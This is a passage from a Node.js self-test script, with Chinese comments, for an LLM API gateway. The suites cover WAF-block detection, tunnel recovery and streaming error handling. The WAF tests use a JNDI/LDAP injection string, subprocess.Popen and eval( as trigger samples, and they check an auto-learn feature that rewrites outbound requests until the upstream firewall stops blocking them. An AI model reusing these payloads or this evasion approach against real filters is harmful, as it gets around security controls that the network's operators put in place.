      probeFn: async (txt) => ({ blocked: /eval\s*\(/i.test(txt), kind: 'waf-502', status: 502 }),
    });
    assert.strictEqual(tailResult.ok, true, '长上下文尾部触发应自学习成功');
    assert.ok(tailResult.probes <= 25, `尾部优先定位应快速收敛（实测 probes=${tailResult.probes}，预期 <= 25）`);
    assert.ok(tailResult.learnedPatterns.some((p) => /eval\(/i.test(p)), `应学到 eval( 规则，实际: ${JSON.stringify(tailResult.learnedPatterns)}`);

    // 4) 同段多触发点（单条超长输出含两处不同符号敏感特征）：verifyBase 验证不应受后半部第二个触发词干扰
    const multiSegBody = Buffer.from(JSON.stringify({
      model: 'deepseek-v4.1-flash',
      input: `${'a'.repeat(600)} ${'${jndi:ldap://a.test}'} ${'b'.repeat(2000)} subprocess.Popen(["ls"]) ${'c'.repeat(400)}`,
    }), 'utf8');
    const multiRes = await wafLearn.learnWafTriggers({
      bodyBuffer: multiSegBody,
      probeFn: async (txt) => {
        const hitJndi = /\$\{jndi:/i.test(txt);
        const hitPopen = /subprocess\.Popen\s*\(/i.test(txt);
        return { blocked: hitJndi || hitPopen, kind: 'waf-html', status: 200 };
      },
    });
    assert.strictEqual(multiRes.ok, true, '同段双触发点应全部识别绕过');
    assert.strictEqual(multiRes.reason, 'learned_and_verified', `双触发点均应验证通过，实际 reason=${multiRes.reason}`);
    const rewrittenMulti = sanitizeMod.rewriteOutboundPayload(multiSegBody, { outboundEnabled: true, outboundKeywords: [] }, {
      extraKeywords: multiRes.learnedPatterns,
      exactReplacements: multiRes.exactReplacements,
    });
    const rewrittenMultiText = rewrittenMulti.body.toString('utf8');
    assert.ok(!/\$\{jndi:/i.test(rewrittenMultiText) && !/subprocess\.Popen\s*\(/i.test(rewrittenMultiText), '重发报文应同时消除两处触发点');

    // 5) 网关端到端：无法提炼安全短词的组合句走 exactReplacements 窗口兜底且不污染 waf-learned.json + 单请求多轮自愈
    const realWafHtml = '<html><head><title>访问禁止</title></head><body>检测到可疑访问，事件编号：2026121899990001</body></html>';
    let stagedRound = 0;
    const deepServer = http.createServer((req, res) => {
      const chunks = [];
      req.on('data', (c) => chunks.push(c));
      req.on('end', () => {
        const raw = Buffer.concat(chunks).toString('utf8');
        const isProbe = req.headers.authorization === 'Bearer zxh-guard-waf-probe';
        // 规则 A：纯停用词组合（仅靠安全词表过滤无法持久化，必须走 exactReplacements 窗口兜底）
        if (raw.includes('the and for with that this from have not are but you all can model input stream messages content role')) {
          res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', server: 'none' });
          res.end(realWafHtml);
          return;
        }
        // 规则 B：模拟超多独立触发词（故意超过单次 learnWafTriggers 的 maxRounds 或分阶段触发），验证网关外层多轮自修复
        const multiTriggers = ['alpha_waf_1(', 'beta_waf_2(', 'gamma_waf_3(', 'delta_waf_4(', 'epsilon_waf_5(', 'zeta_waf_6(', 'eta_waf_7('];
        if (multiTriggers.some((t) => raw.includes(t))) {
          if (!isProbe) stagedRound += 1;
          res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', server: 'none' });
          res.end(realWafHtml);
          return;
        }
        if (isProbe) {
          res.writeHead(401, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: { code: 'gateway.auth_failed', message: 'invalid token' } }));
          return;
        }
        const parsed = raw ? JSON.parse(raw) : null;
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ ok: true, echo: parsed ? parsed.input : '' }));
      });
    });
    await new Promise((resolve) => deepServer.listen(0, '127.0.0.1', resolve));
    const deepUp = { port: deepServer.address().port, close: () => deepServer.close() };
    const deepDataDir = tempDir('waf-deep-data');
    const deepGw = createGateway({
      getConfig: () => baseConfig({
        baseUrl: `http://127.0.0.1:${deepUp.port}/v1`,
        sanitize: { outboundEnabled: true, outboundKeywords: [], wafAutoLearn: true, wafMaxLearnedRules: 50 },
      }),
      dataPath: deepDataDir,
      log: () => {},
      tunnel: stubTunnel(false),
    });
    await deepGw.listen([0]);
    const dPort = deepGw.stats.port;
    try {
      // 5a: 停用词长句触发 -> 必须靠 exactReplacements 透明恢复且不污染 wafRules
      const stopPhrase = 'the and for with that this from have not are but you all can model input stream messages content role';
      const rStop = await request(dPort, {
        path: '/v1/responses',
        body: { model: 'deepseek-v4.1-flash', input: `prefix ${stopPhrase} suffix` },
      });
      assert.strictEqual(rStop.status, 200, `停用词长句应通过 exactReplacements 透明自愈，实际 HTTP ${rStop.status}: ${rStop.text}`);
      assert.strictEqual(JSON.parse(rStop.text).echo, `prefix ${stopPhrase} suffix`, '回包应无损剥离 U+2060');
      assert.strictEqual(deepGw.wafRules.size(), 0, '窗口级 exactReplacements 兜底绝不可污染持久化词表 waf-learned.json');

      // 5b: 单请求含 7 个独立触发词（> 单次 maxRounds=6）-> 外层多轮自修复应无缝跨 2 轮完成并透明返回 200
      const sevenInput = 'call alpha_waf_1(1) beta_waf_2(2) gamma_waf_3(3) delta_waf_4(4) epsilon_waf_5(5) zeta_waf_6(6) eta_waf_7(7)';
      const rSeven = await request(dPort, {
        path: '/v1/responses',
        body: { model: 'deepseek-v4.1-flash', input: sevenInput },
      });
      assert.strictEqual(rSeven.status, 200, `7 个独立触发词应经多轮自修复透明返回 200，实际 HTTP ${rSeven.status}: ${rSeven.text}`);
      assert.strictEqual(JSON.parse(rSeven.text).echo, sevenInput, '多轮自修复后回包应无损还原');
      assert.ok(stagedRound >= 2, `7 个触发词应触发至少 2 轮网关自修复，实际 stagedRound=${stagedRound}`);
      assert.strictEqual(deepGw.stats.wafAutoRecovered, 2, '两次被拦截请求均应各计 1 次 wafAutoRecovered');
    } finally {
      deepGw.close();
      deepUp.close();
    }
  });

  await suite('隧道 HTTP 403/483 HTML 0-Token 基线探针分流（WAF 自愈 vs 隧道单飞重建）与诊断日志摘要', async () => {
    const wafLearn = require(path.join(root, 'lib/waf-learn.js'));
    const sanitizeMod = require(path.join(root, 'lib/sanitize.js'));
    const cfgDefaults = loadConfig({ packageRoot: root, dataPath: tempDir('triage-cfg'), logger: () => {} });

    const campus403Html = '<!DOCTYPE html><html><head><title>访问被禁止</title><style>p{color:#666}</style></head><body><p>访问被禁止</p><p>当前系统仅限校内访问，校外请通过登录校综合服务门户或VPN系统进行访问。</p></body></html>';
    const plain403Html = '<html><head><title>403 Forbidden</title></head><body><p>Access Denied by security rule</p></body></html>';

    // 1) summarizeHtmlResponse 脱敏摘要提取
    const summary = sanitizeMod.summarizeHtmlResponse(campus403Html, {
      headers: { Server: 'none' },
      sanitizeConfig: cfgDefaults.sanitize,
    });
    assert.strictEqual(summary.server, 'none', '应提取上游 Server 头');
    assert.strictEqual(summary.title, '访问被禁止', '应提取 HTML <title>');
    assert.ok(summary.snippet.includes('当前系统仅限校内访问'), `应提取提示句摘要，实际: ${summary.snippet}`);

    // 2) detectWafBlock：不含认证提醒词的 403 页面可识别，含认证提醒词仍交由网关基线探针裁决
    const hitPlain403 = wafLearn.detectWafBlock({
      status: 403,
      contentType: 'text/html; charset=utf-8',
      headers: { server: 'none', 'content-type': 'text/html; charset=utf-8' },
      bodyText: plain403Html,
      routeKind: 'tunnel',
      sanitizeConfig: cfgDefaults.sanitize,
    });
    assert.ok(hitPlain403 && hitPlain403.kind === 'waf-html' && hitPlain403.confidence === 'high', '403 Forbidden 无认证词应判高置信 WAF');

    const hitGeneric403 = wafLearn.detectWafBlock({
      status: 403,
      contentType: 'text/html',
      headers: { 'content-type': 'text/html' },
      bodyText: '<html><body>Blocked</body></html>',
      routeKind: 'tunnel',
      sanitizeConfig: cfgDefaults.sanitize,
    });
    assert.ok(hitGeneric403 && hitGeneric403.kind === 'waf-403' && hitGeneric403.confidence === 'suspected', '隧道 403 HTML 兜底应标为 suspected');

    assert.strictEqual(
      wafLearn.detectWafBlock({
        status: 403,
        contentType: 'text/html; charset=utf-8',
        headers: { server: 'none', 'content-type': 'text/html; charset=utf-8' },
        bodyText: campus403Html,
        routeKind: 'tunnel',
        sanitizeConfig: cfgDefaults.sanitize,
      }),
      null,
      '含“仅限校内访问”提示词的 403 HTML 必须返回 null，交由网关 0-Token 基线探针动态裁决',
    );

    // 3) 网关端到端 Case A：隧道健康 + 正文触发带“仅限校内访问”词样的 HTTP 403 HTML -> 基线 "ok" 返回 401 -> 归类 WAF 并透明自愈
    const proxyA = net.createServer((s) => s.on('error', () => {}));
    await new Promise((r) => proxyA.listen(0, '127.0.0.1', r));
    const proxyBindA = `127.0.0.1:${proxyA.address().port}`;
    const upA = http.createServer((req, res) => {
      const chunks = [];
      req.on('data', (c) => chunks.push(c));
      req.on('end', () => {
        const raw = Buffer.concat(chunks).toString('utf8');
        const isProbe = req.headers.authorization === 'Bearer zxh-guard-waf-probe';
        if (raw.includes('forbidden_403_probe(')) {
          res.writeHead(403, { 'content-type': 'text/html; charset=utf-8', server: 'none' });
          res.end(campus403Html);
          return;
        }
        if (isProbe) {
          res.writeHead(401, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: { code: 'gateway.auth_failed', message: 'invalid token' } }));
          return;
        }
        const parsed = raw ? JSON.parse(raw) : null;
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ ok: true, echo: parsed ? parsed.input : '' }));
      });
    });
    await new Promise((r) => upA.listen(0, '127.0.0.1', r));
    const upPortA = upA.address().port;
    const origSendA = transport.sendUpstream;
    let stopCallsA = 0;
    let autoLearnA = true;
    const fakeTunnelA = {
      external: false,
      ready: () => true,
      isHealthy: () => true,
      touch: () => {},
      invalidate: () => {},
      markDegraded: () => {},
      stop: async () => { stopCallsA += 1; return true; },
      ensureReady: async () => true,
      status: () => ({ state: 'ready', pid: 9001, httpBind: proxyBindA, lastError: '', hint: '', degraded: false }),
    };
    const logsA = [];
    const gwA = createGateway({
      getConfig: () => baseConfig({
        baseUrl: `http://127.0.0.1:${upPortA}/v1`,
        tunnel: { ...baseConfig().tunnel, enabled: true, directFirst: false, httpBind: proxyBindA },
        sanitize: { outboundEnabled: true, outboundKeywords: [], wafAutoLearn: autoLearnA, wafMaxLearnedRules: 50 },
      }),
      dataPath: tempDir('triage-waf-data'),
      tunnel: fakeTunnelA,
      log: (m) => logsA.push(String(m)),
    });
    transport.sendUpstream = async (opts) => origSendA({ ...opts, agent: undefined });
    await gwA.listen([0]);
    try {
      const rOk = await request(gwA.stats.port, {
        path: '/v1/responses',
        body: { model: 'deepseek-v4.1-flash', input: 'run forbidden_403_probe(1) now' },
      });
      assert.strictEqual(rOk.status, 200, `隧道健康时 403 HTML 应经基线分流进入 WAF 自愈，实际 HTTP ${rOk.status}: ${rOk.text}`);
      assert.strictEqual(JSON.parse(rOk.text).echo, 'run forbidden_403_probe(1) now', '自愈后回包应无损剥离 U+2060');
      assert.strictEqual(stopCallsA, 0, '隧道健康时绝不应重启隧道');
      assert.strictEqual(gwA.stats.wafAutoRecovered, 1, '应计 1 次 wafAutoRecovered');

      // 关闭自学习并清空词表 -> 仍应返回精准 HTTP 403 ZHIXIAOHANG_WAF_BLOCKED，不再误报 OFF_CAMPUS
      gwA.wafRules.clear();
      autoLearnA = false;
      const rBlk = await request(gwA.stats.port, {
        path: '/v1/responses',
        body: { model: 'deepseek-v4.1-flash', input: 'run forbidden_403_probe(2) now' },
      });
      assert.strictEqual(rBlk.status, 403, `关闭自学习时应返回 403，实际 ${rBlk.status}: ${rBlk.text}`);
      assert.strictEqual(JSON.parse(rBlk.text).error.code, 'ZHIXIAOHANG_WAF_BLOCKED', '基线通过时应精准报 WAF 拦截而非 OFF_CAMPUS');
      assert.strictEqual(stopCallsA, 0, '基线通过时绝不应重启隧道');
    } finally {
      transport.sendUpstream = origSendA;
      gwA.close();
      proxyA.close();
      upA.close();
    }

    // 4) 网关端到端 Case B：隧道会话软失效（原请求与 "ok" 基线探针均返 HTTP 403 HTML）-> 单飞重启隧道并透明重试成功；重建后仍 483 则输出诊断摘要日志且不死循环
    const proxyB = net.createServer((s) => s.on('error', () => {}));
    await new Promise((r) => proxyB.listen(0, '127.0.0.1', r));
    const proxyBindB = `127.0.0.1:${proxyB.address().port}`;
    let tunnelHealthyAfterRestart = false;
    let alwaysBlock483 = false;
    const upB = http.createServer((req, res) => {
      const chunks = [];
      req.on('data', (c) => chunks.push(c));
      req.on('end', () => {
        if (alwaysBlock483) {
          res.writeHead(483, { 'content-type': 'text/html; charset=utf-8', server: 'none' });
          res.end(campus403Html);
          return;
        }
        if (!tunnelHealthyAfterRestart) {
          res.writeHead(403, { 'content-type': 'text/html; charset=utf-8', server: 'none' });
          res.end(campus403Html);
          return;
        }
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ ok: true, recoveredByTunnelRestart: true }));
      });
    });
    await new Promise((r) => upB.listen(0, '127.0.0.1', r));
    const upPortB = upB.address().port;
    const origSendB = transport.sendUpstream;
    let stopCallsB = 0;
    let degradedCallsB = 0;
    let stoppedB = false;
    const fakeTunnelB = {
      external: false,
      ready: () => true,
      isHealthy: () => tunnelHealthyAfterRestart || degradedCallsB === 0,
      touch: () => {},
      invalidate: () => {},
      markDegraded: () => { degradedCallsB += 1; },
      stop: async () => {
        stopCallsB += 1;
        stoppedB = true;
        return true;
      },
      ensureReady: async () => {
        if (stoppedB) {
          stoppedB = false;
          if (!alwaysBlock483) tunnelHealthyAfterRestart = true;
        }
        return true;
      },
      status: () => ({ state: 'ready', pid: 9002, httpBind: proxyBindB, lastError: '', hint: '', degraded: false }),
    };
    const logsB = [];
    const gwB = createGateway({
      getConfig: () => baseConfig({
        baseUrl: `http://127.0.0.1:${upPortB}/v1`,
        tunnel: { ...baseConfig().tunnel, enabled: true, directFirst: false, httpBind: proxyBindB },
      }),
      dataPath: tempDir('triage-tunnel-data'),
      tunnel: fakeTunnelB,
      log: (m) => logsB.push(String(m)),
    });
    transport.sendUpstream = async (opts) => origSendB({ ...opts, agent: undefined });
    await gwB.listen([0]);
    try {
      const rRec = await request(gwB.stats.port, {
        path: '/v1/responses',
        body: { model: 'deepseek-v4.1-flash', input: 'hello after soft tunnel drift' },
      });
      assert.strictEqual(rRec.status, 200, `隧道软失效经基线探针确认后应单飞重启并透明返回 200，实际 HTTP ${rRec.status}: ${rRec.text}`);
      assert.strictEqual(JSON.parse(rRec.text).recoveredByTunnelRestart, true);
      assert.strictEqual(degradedCallsB, 1, '应标记隧道降级 1 次');
      assert.strictEqual(stopCallsB, 1, '应重启隧道 1 次');
      assert.strictEqual(gwB.stats.tunnelRecoveries, 1, '应记录 1 次 tunnelRecoveries');

      // Case B2: 若重建后仍持续返回 483 HTML，应最多重启 1 次并在日志打印脱敏诊断摘要（server / title / snippet）
      alwaysBlock483 = true;
      const rFail = await request(gwB.stats.port, {
        path: '/v1/responses',
        body: { model: 'deepseek-v4.1-flash', input: 'still blocked' },
      });
      assert.strictEqual(rFail.status, 502, `重启后仍被 483 拦应返回 502，实际 ${rFail.status}`);
      assert.strictEqual(JSON.parse(rFail.text).error.code, 'ZHIXIAOHANG_OFF_CAMPUS');
      assert.strictEqual(stopCallsB, 2, '第二次请求最多重启 1 次（总计 2 次），绝不死循环');
      const sanitizeLog = logsB.find((l) => l.includes('sanitized upstream response'));
      assert.ok(sanitizeLog, '应输出 sanitized upstream response 日志');
      assert.ok(sanitizeLog.includes('server=none'), `日志应包含 Server 头: ${sanitizeLog}`);
      assert.ok(sanitizeLog.includes('title="访问被禁止"'), `日志应包含 HTML title: ${sanitizeLog}`);
      assert.ok(sanitizeLog.includes('当前系统仅限校内访问'), `日志应包含提取出的提示句摘要: ${sanitizeLog}`);
    } finally {
      transport.sendUpstream = origSendB;
      gwB.close();
      proxyB.close();
      upB.close();
    }
  });

  await suite('v1.12.0 流式容错、空流止损防误切隧道、客户端中止短路、hasContentPayload 修复与通用流诊断', async () => {
    const { hasContentPayload } = require(path.join(root, 'lib/gateway.js'));

    // 1) hasContentPayload: 支持 JSON 转义字符起始正文/思考、多协议思考与工具调用，且绝不误匹配错误或元数据对象
    assert.strictEqual(hasContentPayload('data: {"choices":[{"delta":{"content":"\\n"}}]}\n\n'), true, '转义换行开头正文应识别');
    assert.strictEqual(hasContentPayload('data: {"choices":[{"delta":{"content":"\\"quoted\\""}}]}\n\n'), true, '转义引号开头正文应识别');
    assert.strictEqual(hasContentPayload('data: {"choices":[{"delta":{"reasoning_content":"\\n先分析"}}]}\n\n'), true, '转义换行开头 reasoning_content 应识别');
    assert.strictEqual(hasContentPayload('data: {"choices":[{"delta":{"reasoning":"Step 1"}}]}\n\n'), true, 'reasoning 字符串应识别');
    assert.strictEqual(hasContentPayload('data: {"choices":[{"delta":{"thinking":"Plan"}}]}\n\n'), true, 'thinking 字符串应识别');
    assert.strictEqual(hasContentPayload('data: {"type":"response.reasoning_summary_text.delta","delta":"\\n"}\n\n'), true, 'Responses 思考摘要事件应识别');
    assert.strictEqual(hasContentPayload('event: response.reasoning_text.delta\ndata: {}\n\n'), true, 'Responses reasoning_text 事件名应识别');
    assert.strictEqual(hasContentPayload('data: {"type":"response.refusal.delta","delta":"no"}\n\n'), true, 'Responses refusal 事件应识别');
    assert.strictEqual(hasContentPayload('data: {"type":"content_block_delta","delta":{"type":"text_delta","text":"\\n"}}\n\n'), true, 'Anthropic text_delta 转义字符应识别');
    assert.strictEqual(hasContentPayload('data: {"type":"content_block_delta","delta":{"type":"thinking_delta","thinking":"hmm"}}\n\n'), true, 'Anthropic thinking_delta 应识别');
    assert.strictEqual(hasContentPayload('data: {"type":"content_block_start","content_block":{"type":"tool_use","id":"t1"}}\n\n'), true, 'Anthropic tool_use 应识别');

    assert.strictEqual(hasContentPayload('data: {"choices":[{"delta":{"role":"assistant","content":""}}]}\n\n'), false, '空 content 不应误判');
    assert.strictEqual(hasContentPayload('data: {"choices":[{"delta":{"content":null,"reasoning":null}}]}\n\n'), false, 'null 字段不应误判');
    assert.strictEqual(hasContentPayload('data: {"type":"response.created","response":{"id":"r1","status":"in_progress","reasoning":{"effort":"medium"}}}\n\n'), false, 'Responses 元数据中的 reasoning 对象不应误判');
    assert.strictEqual(hasContentPayload('data: {"error":{"message":"rate limit","type":"server_error","code":"500"}}\n\n'), false, '错误 JSON 元数据不应误判');
    assert.strictEqual(hasContentPayload('data: {"type":"content_block_delta","delta":{"type":"text_delta","text":""}}\n\n'), false, '空 Anthropic text_delta 不应误判');
    assert.strictEqual(hasContentPayload('data: [DONE]\n\n'), false, '纯 DONE 不应误判');

    let scenario = 'long_silence_empty';
    let hits = 0;
    let upstreamClosedOnAbort = false;
    const timers = new Set();
    const trackTimer = (fn, ms) => {
      const t = setTimeout(() => { timers.delete(t); fn(); }, ms);
      timers.add(t);
      return t;
    };
    const fakeUp = http.createServer((req, res) => {
      const chunks = [];
      req.on('data', (c) => chunks.push(c));
      req.on('end', () => {
        if (req.url === '/v1/models') {
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ object: 'list', data: [] }));
          return;
        }
        hits += 1;
        if (scenario === 'long_silence_empty') {
          res.writeHead(200, { 'content-type': 'text/event-stream; charset=utf-8' });
          res.write(': keep-alive\n\n');
          trackTimer(() => {
            if (!res.writableEnded && !res.destroyed) res.end('data: [DONE]\n\n');
          }, 220);
          return;
        }
        if (scenario === 'fast_always_empty') {
          res.writeHead(200, { 'content-type': 'text/event-stream; charset=utf-8' });
          res.end('data: {"choices":[{"delta":{"role":"assistant","content":""}}]}\n\ndata: [DONE]\n\n');
          return;
        }
        if (scenario === 'header_timeout') {
          trackTimer(() => {
            if (!res.writableEnded && !res.destroyed) {
              res.writeHead(200, { 'content-type': 'application/json' });
              res.end('{"late":true}');
            }
          }, 600);
          return;
        }
        if (scenario === 'hold_for_client_abort') {
          res.writeHead(200, { 'content-type': 'text/event-stream; charset=utf-8' });
          res.write('data: {"choices":[{"delta":{"role":"assistant","content":""}}]}\n\n');
          req.on('close', () => { upstreamClosedOnAbort = true; });
          res.on('close', () => { upstreamClosedOnAbort = true; });
          trackTimer(() => {
            if (!res.writableEnded && !res.destroyed) res.end('data: [DONE]\n\n');
          }, 1500);
          return;
        }
        if (scenario === 'normal_escaped_and_reasoning') {
          res.writeHead(200, { 'content-type': 'text/event-stream; charset=utf-8' });
          res.write('data: {"id":"c1","model":"deepseek-v4.1-flash","choices":[{"delta":{"reasoning_content":"\\n先思考"}}]}\n\n');
          res.write('data: {"id":"c1","model":"deepseek-v4.1-flash","choices":[{"delta":{"content":"\\n\\"答案\\""}}]}\n\n');
          res.write('data: {"id":"c1","model":"deepseek-v4.1-flash","choices":[{"delta":{"tool_calls":[{"index":0,"id":"call_1","function":{"name":"ping"}}]}}]}\n\n');
          res.end('data: [DONE]\n\n');
          return;
        }
        if (scenario === 'mid_stream_upstream_drop') {
          res.writeHead(200, { 'content-type': 'text/event-stream; charset=utf-8' });
          res.write('data: {"id":"c2","choices":[{"delta":{"content":"partial"}}]}\n\n');
          trackTimer(() => {
            try { res.socket.destroy(); } catch { /* ignore */ }
          }, 50);
          return;
        }
        res.writeHead(404);
        res.end('not found');
      });
    });
    await new Promise((resolve) => fakeUp.listen(0, '127.0.0.1', resolve));
    const upPort = fakeUp.address().port;

    let tunnelEnsureReadyCalls = 0;
    const countingTunnel = {
      status: () => ({ state: 'stopped' }),
      ensureReady: async () => { tunnelEnsureReadyCalls += 1; return false; },
      touch: () => {},
      isHealthy: () => true,
    };
    let upstreamTimeoutMs = 5_000;
    const cfg = () => baseConfig({
      baseUrl: `http://127.0.0.1:${upPort}/v1`,
      upstreamTimeoutMs,
      retry: { ...baseConfig().retry, minDelayMs: 30, emptyStreamRetries: 2 },
      tunnel: { ...baseConfig().tunnel, enabled: true, directFirst: true },
    });
    const gw = createGateway({
      getConfig: cfg,
      log: () => {},
      tunnel: countingTunnel,
      emptyStreamSilenceNoRetryMs: 160,
      emptyStreamMaxElapsedMs: 280,
    });
    await gw.listen([0]);
    try {
      // 2) 长静默空流：直接止损返回 502，不再空流重试、绝不误切私有隧道
      scenario = 'long_silence_empty';
      hits = 0;
      tunnelEnsureReadyCalls = 0;
      const rLong = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'deepseek-v4.1-flash', stream: true } });
      assert.strictEqual(rLong.status, 502, `长静默空流应止损返回 502，实际 ${rLong.status}`);
      const longErr = JSON.parse(rLong.text).error;
      assert.strictEqual(longErr.code, 'empty_stream');
      assert.strictEqual(longErr.stop_loss, 'long_silence');
      assert.strictEqual(longErr.route, 'direct');
      assert.strictEqual(longErr.retries, 0);
      assert.strictEqual(hits, 1, '长静默空流止损后不得重试第二次');
      assert.strictEqual(tunnelEnsureReadyCalls, 0, '长静默空流绝不能误切私有隧道');
      assert.strictEqual(gw.stats.emptyStreamRetries, 0);
      assert.strictEqual(gw.stats.emptyStreamStopLosses, 1);
      assert.strictEqual(gw.statusSnapshot().lastRequest.emptyStreamStopLoss, 'long_silence');
      assert.strictEqual(gw.statusSnapshot().lastRequest.aborted, false);

      // 3) 快速连续空流耗尽重试后直接返回 502，同样不误切私有隧道
      scenario = 'fast_always_empty';
      hits = 0;
      tunnelEnsureReadyCalls = 0;
      const rFastEmpty = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'deepseek-v4.1-flash', stream: true } });
      assert.strictEqual(rFastEmpty.status, 502);
      const fastErr = JSON.parse(rFastEmpty.text).error;
      assert.strictEqual(fastErr.code, 'empty_stream');
      assert.strictEqual(fastErr.stop_loss, 'retries_exhausted');
      assert.strictEqual(hits, 3, '1 次初发 + 2 次快速空流重试 = 3 次');
      assert.strictEqual(tunnelEnsureReadyCalls, 0, '上游已返 200 SSE，空流耗尽后不得误切隧道');

      // 4) 上游响应头超时（upstream timeout）直接止损返回 502，不误切私有隧道
      scenario = 'header_timeout';
      hits = 0;
      tunnelEnsureReadyCalls = 0;
      upstreamTimeoutMs = 150;
      const rTimeout = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'deepseek-v4.1-flash', stream: true } });
      upstreamTimeoutMs = 5_000;
      assert.strictEqual(rTimeout.status, 502);
      const toErr = JSON.parse(rTimeout.text).error;
      assert.strictEqual(toErr.code, 'upstream_timeout');
      assert.strictEqual(toErr.stop_loss, 'upstream_timeout');
      assert.strictEqual(hits, 1, '响应头超时不得二次发包');
      assert.strictEqual(tunnelEnsureReadyCalls, 0, '上游响应头超时不得误切私有隧道');

      // 5) 客户端在首包缓冲阶段主动中止 -> 立即短路，零重试、零误切隧道、上游连接及时关闭、aborted=true
      scenario = 'hold_for_client_abort';
      hits = 0;
      tunnelEnsureReadyCalls = 0;
      upstreamClosedOnAbort = false;
      const emptyRetriesBeforeAbort = gw.stats.emptyStreamRetries;
      await new Promise((resolve) => {
        const clientReq = http.request({
          hostname: '127.0.0.1',
          port: gw.stats.port,
          path: '/v1/chat/completions',
          method: 'POST',
          headers: { 'content-type': 'application/json' },
        }, () => {});
        clientReq.on('error', () => {});
        clientReq.end(JSON.stringify({ model: 'deepseek-v4.1-flash', stream: true }));
        setTimeout(() => {
          clientReq.destroy();
          setTimeout(resolve, 140);
        }, 70);
      });
      assert.strictEqual(hits, 1, '客户端中止后严禁触发空流重试');
      assert.strictEqual(gw.stats.emptyStreamRetries, emptyRetriesBeforeAbort, '客户端中止不得污染 emptyStreamRetries');
      assert.strictEqual(tunnelEnsureReadyCalls, 0, '客户端中止不得触发切隧道');
      assert.strictEqual(upstreamClosedOnAbort, true, '客户端中止应及时销毁上游连接');
      assert.strictEqual(gw.statusSnapshot().lastRequest.aborted, true, '真实客户端中止应记录 aborted=true');

      // 6a) 正常 200 SSE（转义字符起始 + 思考 + 工具调用）：aborted=false 且记录通用 streamDiag
      scenario = 'normal_escaped_and_reasoning';
      hits = 0;
      const rOk = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'deepseek-v4.1-flash', stream: true } });
      assert.strictEqual(rOk.status, 200);
      assert.ok(rOk.text.includes('先思考') && rOk.text.includes('答案'), '应完整透传转义字符开头的思考与正文');
      assert.strictEqual(hits, 1);
      const okRec = gw.statusSnapshot().lastRequest;
      assert.strictEqual(okRec.aborted, false, '正常 200 SSE 结束绝不能误标 aborted=true');
      assert.ok(okRec.streamDiag, '应记录通用 streamDiag');
      assert.strictEqual(okRec.streamDiag.sawReasoning, true);
      assert.strictEqual(okRec.streamDiag.sawContent, true);
      assert.strictEqual(okRec.streamDiag.sawToolCall, true);
      assert.strictEqual(okRec.streamDiag.returnedModel, 'deepseek-v4.1-flash');
      assert.strictEqual(typeof okRec.streamDiag.ttftMs, 'number');

      // 6b) 上游首包发出后中途断流：应记 streamError，绝不能误标 aborted=true
      scenario = 'mid_stream_upstream_drop';
      await new Promise((resolve) => {
        const clientReq = http.request({
          hostname: '127.0.0.1',
          port: gw.stats.port,
          path: '/v1/chat/completions',
          method: 'POST',
          headers: { 'content-type': 'application/json' },
        }, (res) => {
          res.on('data', () => {});
          res.on('error', () => setTimeout(resolve, 60));
          res.on('close', () => setTimeout(resolve, 60));
          res.on('end', () => setTimeout(resolve, 60));
        });
        clientReq.on('error', () => setTimeout(resolve, 60));
        clientReq.end(JSON.stringify({ model: 'deepseek-v4.1-flash', stream: true }));
      });
      const dropRec = gw.statusSnapshot().lastRequest;
      assert.strictEqual(dropRec.aborted, false, '上游中途断流不得误标为客户端取消 aborted=true');
      assert.ok(dropRec.streamError, '上游中途断流应记录 streamError');
    } finally {
      for (const t of timers) clearTimeout(t);
      gw.close();
      fakeUp.close();
    }
  });

  const failed = results.filter((r) => !r.ok);
  console.log(`\n结果: ${results.length - failed.length}/${results.length} 通过`);
  if (failed.length > 0) {
    for (const f of failed) console.log(` - ${f.name}: ${f.error && f.error.stack ? f.error.stack.split('\n').slice(0, 4).join('\n   ') : f.error}`);
    process.exit(1);
  } else {
    process.exit(0);
  }
}

main().catch((error) => {
  console.error('自测脚本崩溃：', error);
  process.exit(1);
});